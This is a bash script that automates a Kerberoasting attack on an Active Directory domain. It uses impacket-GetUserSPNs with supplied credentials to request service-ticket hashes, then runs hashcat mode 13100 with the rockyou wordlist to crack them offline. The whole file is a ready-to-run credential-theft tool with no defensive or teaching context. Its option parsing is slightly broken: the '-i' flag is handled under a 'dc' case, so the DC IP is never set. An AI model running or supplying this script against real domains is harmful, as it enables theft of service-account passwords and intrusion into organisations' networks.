#!/bin/bash

DOMAIN=""
USERNAME=""
PASSWORD=""
DC_IP=""
OUTPUT_FILE="hash.txt"
DEFAULT_WORDLIST="/usr/share/wordlists/rockyou.txt"


while getopts "hd:u:p:i:" opt; 
do
	case $opt in 
		h) echo "Usage: $0 [-d Domain] [-u Username] [-p Password] [-i DC IP]"
		exit 1;;
		d) DOMAIN="$OPTARG";;
		u) USERNAME="$OPTARG";;
		p) PASSWORD="$OPTARG";;
		dc) DC_IP="$OPTARG";;
	esac
done	

if [ "$#" -lt 4 ]
then
	exit 1
fi

request_spn() {

impacket-GetUserSPNs "$DOMAIN"/"$USERNAME":"$PASSWORD" -request -outputfile "$OUTPUT_FILE"

}

crack_hash() {

	hashcat -m 13100 "$OUTPUT_FILE" "$DEFAULT_WORDLIST"

}

main() {
	request_spn
	crack_hash
}

main